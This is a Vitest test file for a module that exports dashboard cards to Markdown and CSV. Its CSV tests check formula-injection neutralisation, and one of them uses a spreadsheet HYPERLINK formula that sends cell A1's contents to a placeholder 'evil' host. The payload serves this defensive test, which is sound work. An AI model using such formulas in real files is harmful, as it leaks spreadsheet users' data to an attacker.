import { describe, expect, it } from 'vitest';
import { cardBody, cell, csvCell, toCsv, toMarkdown } from './export';
import { Board, type BoardT, type CardInputT, type CardT } from './schema';

const AT = '2026-12-01T10:00:00.000Z';
const card = (input: CardInputT): CardT => ({ ...input, updatedAt: AT });
const body = (content: CardInputT['content']) => cardBody(card({ id: 'c', title: 'C', content }));

function board(cards: CardInputT[], extra: Partial<BoardT> = {}): BoardT {
  return Board.parse({ id: 'demo', title: 'Démo', columns: 12, sections: [], cards: cards.map(card), createdAt: AT, updatedAt: AT, version: 7, ...extra });
}

describe('toMarkdown', () => {
  it('writes frontmatter, title, unsectioned cards first, then sections in order', () => {
    const b = board(
      [
        { id: 'late', title: 'In S2', section: 's2', content: { type: 'markdown', markdown: 'two' } },
        { id: 'top', title: 'Top', subtitle: 'line\nbreak', tone: 'warning', source: 'git log', content: { type: 'markdown', markdown: 'one' } },
        { id: 'early', title: 'In S1', section: 's1', content: { type: 'markdown', markdown: 'three' } },
      ],
      { subtitle: 'Sub', sections: [{ id: 's1', title: 'First', description: 'About' }, { id: 's2', title: 'Second' }] },
    );
    const md = toMarkdown(b, { url: 'http://127.0.0.1:3333/b/demo' });
    expect(md.startsWith('---\ntitle: "Démo"\nboard: "demo"\nversion: 7\nupdated: "' + AT + '"\nurl: "http://127.0.0.1:3333/b/demo"\n---\n\n# Démo\n\nSub')).toBe(true);
    expect(md.indexOf('### Top')).toBeLessThan(md.indexOf('## First'));
    expect(md.indexOf('## First')).toBeLessThan(md.indexOf('## Second'));
    expect(md).toContain('*line break · warning · source : git log · mis à jour ' + AT + '*');
    expect(md).toContain('## First\n\nAbout');
  });

  it('filters by section, cards and issues, and says when nothing is left', () => {
    const b = board(
      [
        { id: 'ok', title: 'Fine', content: { type: 'kpi', value: 1 } },
        { id: 'bad', title: 'Broken', section: 's', content: { type: 'status', items: [{ label: 'db', status: 'error' }] } },
      ],
      { sections: [{ id: 's', title: 'S' }] },
    );
    expect(toMarkdown(b, { section: 's', frontmatter: false })).not.toContain('Fine');
    expect(toMarkdown(b, { section: 's' })).toContain('section: "s"');
    expect(toMarkdown(b, { cards: ['ok'] })).not.toContain('Broken');
    const issues = toMarkdown(b, { onlyIssues: true });
    expect(issues).toContain('Broken');
    expect(issues).not.toContain('Fine');
    expect(toMarkdown(board([]), { onlyIssues: true })).toContain('*Aucun problème.*');
    expect(toMarkdown(board([]))).toContain('*Aucune carte.*');
  });

  it('escapes pipes, backslashes and newlines in tables, and aligns columns', () => {
    const md = body({
      type: 'table',
      columns: [
        { key: 'a', header: 'A|B', align: 'end' },
        { key: 'p', header: 'Pct', format: 'percent', align: 'center' },
        { key: 's', header: 'State', format: 'status' },
      ],
      rows: [{ a: 'x|y\nz \\ w', p: 0.425, s: 'error' }, { a: null, p: 'n/a', s: 'odd' }],
    });
    expect(md.split('\n')).toEqual(['| A\\|B | Pct | State |', '| ---: | :---: | :--- |', '| x\\|y<br>z \\\\ w | 42.5 % | Erreur |', '|  | n/a | odd |']);
    expect(body({ type: 'table', columns: [{ key: 'a', header: 'A' }], rows: [] })).toBe('*Aucune ligne.*');
    expect(cell(true)).toBe('true');
  });

  it('turns alerts into Obsidian callouts and math into $$ blocks', () => {
    expect(body({ type: 'alert', status: 'error', message: 'Disk\nfull', description: 'Free space\n\nnow' })).toBe('> [!danger] Disk full\n> Free space\n>\n> now');
    expect(body({ type: 'alert', status: 'info', message: 'FYI' })).toBe('> [!info] FYI');
    expect(body({ type: 'math', latex: '\\frac{a}{b}', caption: 'ratio' })).toBe('$$\n\\frac{a}{b}\n$$\n\nratio');
  });

  it('fences code with more backticks than it holds', () => {
    expect(body({ type: 'code', code: 'a ``` b', language: 'ts', filename: 'x.ts' })).toBe('`x.ts`\n\n````ts\na ``` b\n````');
    expect(body({ type: 'code', code: '+a\n-b', diff: true })).toBe('```diff\n+a\n-b\n```');
  });

  it('describes figures, maps and every other content type', () => {
    expect(body({ type: 'figure', view: { xMin: 0, xMax: 1, yMin: 0, yMax: 1 }, shapes: [], description: 'Nothing' })).toBe('*Figure : Nothing.*');
    const fig = body({
      type: 'figure',
      view: { xMin: 0, xMax: 4, yMin: 0, yMax: 4 },
      shapes: [
        { kind: 'point', x: 1, y: 1, label: 'A' },
        { kind: 'point', x: 2, y: 2 },
        { kind: 'text', x: 3, y: 3, text: 'note' },
      ],
      description: 'Two points',
    });
    expect(fig).toBe('*Figure : Two points.*\n\nFormes : 2 point, 1 text.\n\nLibellés : A, note.');
    expect(body({ type: 'figure', view: { geo: { projection: 'mercator', region: 'europe' } }, shapes: [{ kind: 'region', iso: 'FRA', color: 1 }] })).toBe(
      '*Figure (carte europe) : 1 region.*',
    );
    expect(body({ type: 'figure', view: { geo: { projection: 'equirect' } }, shapes: [] })).toBe('*Figure (carte world) : vide.*');
    expect(body({ type: 'kpi', value: 42, unit: 'ms', caption: 'p95', delta: { value: '+3', direction: 'up' }, status: 'warning' })).toBe('**42 ms** (+3) · Attention\n\np95');
    expect(body({ type: 'kpi', value: 'n/a' })).toBe('**n/a**');
    expect(body({ type: 'markdown', markdown: '# hi' })).toBe('# hi');
    expect(body({ type: 'chart', kind: 'line', x: 'd', series: [{ key: 'v', label: 'Value' }], data: [{ d: 'mon', v: 1 }], unit: 'ms' })).toBe(
      '*Graphique line (ms), 1 point(s).*\n\n| d | Value |\n| :--- | :--- |\n| mon | 1 |',
    );
    expect(body({ type: 'chart', kind: 'bar', x: 'd', series: [{ key: 'v' }], data: [] })).toBe('*Graphique bar, 0 point(s).*');
    expect(body({ type: 'metadata', items: [{ label: 'k', value: 'v' }] })).toContain('| k | v |');
    expect(body({ type: 'status', items: [{ label: 'api', status: 'ok', detail: 'fine' }] })).toContain('| api | OK | fine |');
    expect(
      body({
        type: 'list',
        ordered: true,
        items: [
          { label: 'Doc [v2]', href: 'https://x.example/a b', description: 'read', meta: 'me', status: 'info' },
          { label: 'Local', href: 'card:abc' },
        ],
      }),
    ).toBe('1. [Doc \\[v2\\]](https://x.example/a%20b) — read (me) · Info\n2. Local');
    expect(body({ type: 'list', items: [{ label: 'x' }] })).toBe('- x');
    expect(body({ type: 'progress', items: [{ label: 'p', value: 3, max: 4, status: 'ok' }, { label: 'q', value: 50, valueLabel: 'half' }] })).toBe('- p : 3 / 4 (75 %) · OK\n- q : half (50 %)');
    expect(body({ type: 'gauge', items: [{ label: 'cpu', value: 40, unit: '%', caption: 'now' }] })).toBe('- cpu : 40 % (0 – 100) — now');
    expect(
      body({ type: 'timeline', events: [{ time: '2026-01-01', label: 'go', end: '2026-01-02', lane: 'ops', description: 'start', status: 'ok' }, { time: 'J-1', label: 'prep' }] }),
    ).toBe('- **2026-01-01** go (→ 2026-01-02) [ops] — start · OK\n- **J-1** prep');
    expect(body({ type: 'log', lines: [{ text: 'boom', level: 'error', time: '10:00' }, { text: 'plain' }] })).toBe('```text\n10:00 [error] boom\nplain\n```');
    expect(
      body({
        type: 'kanban',
        columns: [
          { id: 'todo', label: 'À faire' },
          { id: 'done', label: 'Fait' },
        ],
        items: [{ label: 'x', column: 'todo', meta: 'me', href: 'https://x.example' }],
      }),
    ).toBe('**À faire** (1)\n- [x](https://x.example) (me)\n\n**Fait** (0)');
  });

  it('writes prompts with their answer, quizzes with folded answers, trees as nested lists', () => {
    const open = body({ type: 'prompt', question: 'Go?', fields: [{ id: 'go', kind: 'choice', label: 'Go', options: ['y', 'n'] }] });
    expect(open).toBe('Go?\n\n- Go (y / n)\n\n*En attente de réponse.*');
    const answered = body({
      type: 'prompt',
      question: 'Pick',
      state: 'answered',
      fields: [
        { id: 'many', kind: 'choice', label: 'Many', options: ['a', 'b'], multiple: true },
        { id: 'n', kind: 'number', label: 'N' },
      ],
      answer: { values: { many: ['a', 'b'] }, at: AT },
    });
    expect(answered).toContain('> [!success] Réponse (' + AT + ')\n> Many : a, b\n> N : —');
    const checked = body({ type: 'prompt', question: 'Ok?', state: 'answered', fields: [{ id: 'ok', kind: 'checkbox', label: 'Ok' }], answer: { values: { ok: true }, at: AT } });
    expect(checked).toContain('> Ok : Oui');
    expect(body({ type: 'quiz', questions: [{ id: 'q', prompt: '1+1?', choices: ['1', '2'], answer: '2', explanation: 'sum' }] })).toBe(
      '1. 1+1?\n   - 1\n   - 2\n   > [!question-] Réponse\n   > 2\n   >\n   > sum',
    );
    const tree = body({
      type: 'tree',
      nodes: [
        { id: 'child', parent: 'root', label: 'Child', meta: '3 MB', status: 'warning' },
        { id: 'root', label: 'Root', href: 'https://x.example' },
        { id: 'leaf', parent: 'child', label: 'Leaf' },
      ],
    });
    expect(tree).toBe('- [Root](https://x.example)\n  - Child — 3 MB · Attention\n    - Leaf');
  });
});

const csv = (content: CardInputT['content'], delimiter?: string) => toCsv(card({ id: 'c', title: 'C', content }), { delimiter });

describe('CSV', () => {
  it('neutralizes formulas but keeps numbers, and quotes what needs it', () => {
    expect(csvCell('=1+2')).toBe("'=1+2");
    expect(csvCell('+33 6')).toBe("'+33 6");
    expect(csvCell('-x')).toBe("'-x");
    expect(csvCell('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(csvCell('\tx')).toBe('"\'\tx"');
    expect(csvCell(-5)).toBe('-5');
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('a;b', ';')).toBe('"a;b"');
    // A French Excel splits on ";" even in a comma-separated file: the formula must stay inside a quoted cell.
    expect(csvCell('a;=1+1')).toBe('"a;=1+1"');
    expect(csvCell('x;=HYPERLINK("http://evil/?"&A1;"clic")')).toBe('"x;=HYPERLINK(""http://evil/?""&A1;""clic"")"');
    expect(csvCell('a,b', ';')).toBe('"a,b"');
    expect(csvCell('a\tb')).toBe('"a\tb"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell('two\nlines')).toBe('"two\nlines"');
    expect(csvCell(null)).toBe('');
    expect(csvCell(false)).toBe('false');
  });

  it('exports the records of each tabular card type, null for the others', () => {
    expect(csv({ type: 'table', columns: [{ key: 'a', header: 'A' }, { key: 'b', header: 'B' }], rows: [{ a: 1, b: 'x' }, { a: null }] })).toBe('A,B\r\n1,x\r\n,\r\n');
    expect(csv({ type: 'chart', kind: 'line', x: 'd', series: [{ key: 'v', label: 'V' }], data: [{ d: 'mon', v: 2 }] }, ';')).toBe('d;V\r\nmon;2\r\n');
    expect(csv({ type: 'kpi', value: 1, sparkline: [3, 4] })).toBe('index,value\r\n1,3\r\n2,4\r\n');
    expect(csv({ type: 'kpi', value: 1 })).toBeNull();
    expect(csv({ type: 'markdown', markdown: 'x' })).toBeNull();
    const kinds: CardInputT['content'][] = [
      { type: 'metadata', items: [{ label: 'k', value: 'v' }] },
      { type: 'status', items: [{ label: 'k', status: 'ok' }] },
      { type: 'list', items: [{ label: 'k' }] },
      { type: 'progress', items: [{ label: 'k', value: 1 }] },
      { type: 'gauge', items: [{ label: 'k', value: 1 }] },
      { type: 'timeline', events: [{ time: 't', label: 'k' }] },
      { type: 'log', lines: [{ text: 'k' }] },
      { type: 'kanban', columns: [{ id: 'a', label: 'A' }, { id: 'b', label: 'B' }], items: [{ label: 'k', column: 'a' }] },
      { type: 'tree', nodes: [{ id: 'k', label: 'k' }] },
    ];
    for (const content of kinds) expect({ type: content.type, csv: csv(content) }).toEqual({ type: content.type, csv: expect.stringMatching(/\r\n.*k/) });
  });
});
